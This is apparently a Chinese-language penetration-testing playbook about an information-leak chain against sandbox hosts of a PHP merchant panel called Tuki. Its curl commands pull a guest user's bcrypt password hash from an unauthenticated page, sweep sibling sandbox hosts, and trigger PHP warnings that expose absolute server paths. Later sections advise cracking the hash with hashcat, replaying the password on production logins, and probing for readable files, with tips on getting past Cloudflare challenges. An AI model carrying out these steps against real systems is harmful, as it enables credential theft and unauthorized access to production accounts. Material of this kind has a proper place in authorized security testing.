# Tuki/PHP 商户面板 sandbox：未认证泄露完整 guest 用户行 + PHP 绝对路径

## 一句话
`<role>-sandbox.<domain>` 形式的 Tuki 面板沙箱没有前置挑战，**匿名 GET `/` 就把整条 user 表记录写进 `window.clientData`**（bcrypt 口令哈希、email、login_errors、status、group_id）；同一部署 `display_errors=on`，`POST /login/do` 故意不带 `Accept-Language` 即回显部署绝对路径与框架文件名行号。

## 前置条件
1. 目标是 Tuki 自研 PHP 框架的商户/分销面板：
   - 登录页 `<title>` 形如 `<Product>-Sandbox`；
   - 会话 cookie 名 `<product>_sess_id`（PHP 原生 26 位 base32，见 kb 负向条目：不可伪造）；
   - 后端目录结构含 `lib/pin_api/PinAPIUtils.php`。
2. 存在**连字符形式**的沙箱主机 `<role>-sandbox.<domain>`（如 `merchant-sandbox` / `reseller-sandbox`）；点号形式 `<role>.sandbox.<domain>` 不一定是同一套。
3. 该沙箱主机**未挂 Cloudflare 挑战**（裸请求即 200 真页面）。
4. 执行侧必须 `curl --noproxy '*'` 直连，串行 ≥3s，只读。

## 复现步骤

### 0) 阴性基线
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS --noproxy '*' -A "$UA" -o base.html \
  -w 'base %{http_code} %{size_download}\n' https://<role>-sandbox.<domain>/
```
期望：`200`，体积数 KB，`<title>` 含 `-Sandbox`，**没有** `cf-mitigated: challenge`。

### 1) 一发取回整行 guest 用户
```bash
curl -sS --noproxy '*' -A "$UA" -D hdr.txt \
  https://<role>-sandbox.<domain>/ -o home.html
grep -o 'window\.clientData[^;]*' home.html | head -c 2000
```
响应头应带 `Set-Cookie: <product>_sess_id=...`；正文结构（字段名按实际版本可能略异，但 `password` 一定在）：
```js
window.clientData = {
  "user": {
    "id": 10000, "group_id": 2, "name": "guest",
    "email": "guest@<domain>", "mobile_prefix": "60",
    "password": "$2y$10$<REDACTED-24字符盐+31字符哈希>",
    "status": "active", "login_errors": 5, ...
  }, ...
}
```

### 2) 横向兄弟沙箱
```bash
for r in merchant reseller agent; do
  curl -sS --noproxy '*' -A "$UA" "https://$r-sandbox.<domain>/" -o "$r.html" \
    -w "$r %{http_code} %{size_download}\n"
  grep -c '\$2y\$10\$' "$r.html"
done
```
同族沙箱通常共享同一份代码与同一份初始数据（实测两个角色沙箱返回**同一 id=10000 的 guest 行与同一 bcrypt 哈希**，且该哈希与生产 `<role>.<domain>` 上的完全一致 → 说明跨环境同库/同初始口令）。

### 3) 触发 display_errors 取绝对路径
关键点：**不要发送** `Accept-Language` 请求头（不是发送空值，是整条不出现）。
```bash
curl -sS --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=guest%40<domain>&password=<任意>' \
  https://<role>-sandbox.<domain>/login/do
```
命中回显：
```
<b>Warning</b>:  Undefined array key "HTTP_ACCEPT_LANGUAGE" in <b>/var/www/<app>/lib/pin_api/PinAPIUtils.php</b> on line <b>56</b>
{"code":-1,"message":"<account has been locked | access denied ...>"}
```
`/var/www/<app>/` 中的 `<app>` 直接暴露应用目录名（merchant / reseller 各有独立目录）。

## 判据（缺一不成立）
1. 零 Cookie 零账号，`GET /` → `200` + `window.clientData.user.password` 为 `$2y$10$...`（bcrypt）；
2. 同请求 `Set-Cookie: <product>_sess_id`（证明是应用层而非静态快照）；
3. `POST /login/do` 无 `Accept-Language` → 正文首段出现 `Warning` + `/var/www/<app>/...PinAPIUtils.php:56`；
4. 兄弟角色沙箱复现同一行 → 排除单实例脏数据。

## 影响面（按证据分级）
- **凭据材料泄露**：bcrypt 哈希可直接送 hashcat（mode 3200）离线破解；sandbox 与生产同哈希 → 破出的口令可回灌生产 `/login/do`。本轮 guest 账号为 locked 态，哈希未直接验活，故定级 medium 而非 high。
- **部署路径泄露**：`/var/www/<app>/` 供后续 LFI/日志投毒/模板路径推理使用。
- **状态信息**：`login_errors` / `status` / `group_id` 给出账号锁定计数与权限组，可用来判断能否继续尝试同一 id。

## 后续可走
1. 哈希离线破解 → 生产 `<role>.<domain>/login/do` 回灌（注意失败计数，别把账号锁死）。
2. 用绝对路径探同目录下可读文件（`/lib/`、`/web/`、`/config/`）是否也被静态下发。
3. 换角色（merchant/reseller/agent/partner…）与换 zone 重复步骤 1–3。

## 失败常见原因
| 现象 | 原因 |
|---|---|
| `403` + `cf-mitigated: challenge` / `Just a moment` | 打到了生产主机，或该沙箱也上了 CF → 换连字符形式的其他角色主机 |
| DNS 不解析 | 沙箱名只出现在 CT 证书 SAN/子域枚举结果里 → `--resolve` 或先枚举 |
| grep 不到 `clientData` | 首页被缓存成静态壳，或当前版本只对未登录访客注入 → 清 Cookie 再请求 |
| `/login/do` 回 HTML 登录页 | 方法/路径错（Tuki 为 `POST /login/do`），或带了 `X-Requested-With` 落进 AJAX 兜底 |
| 有 Warning 但不含路径 | `display_errors` 已关 → 该实例只保留第 1 步的数据泄露面 |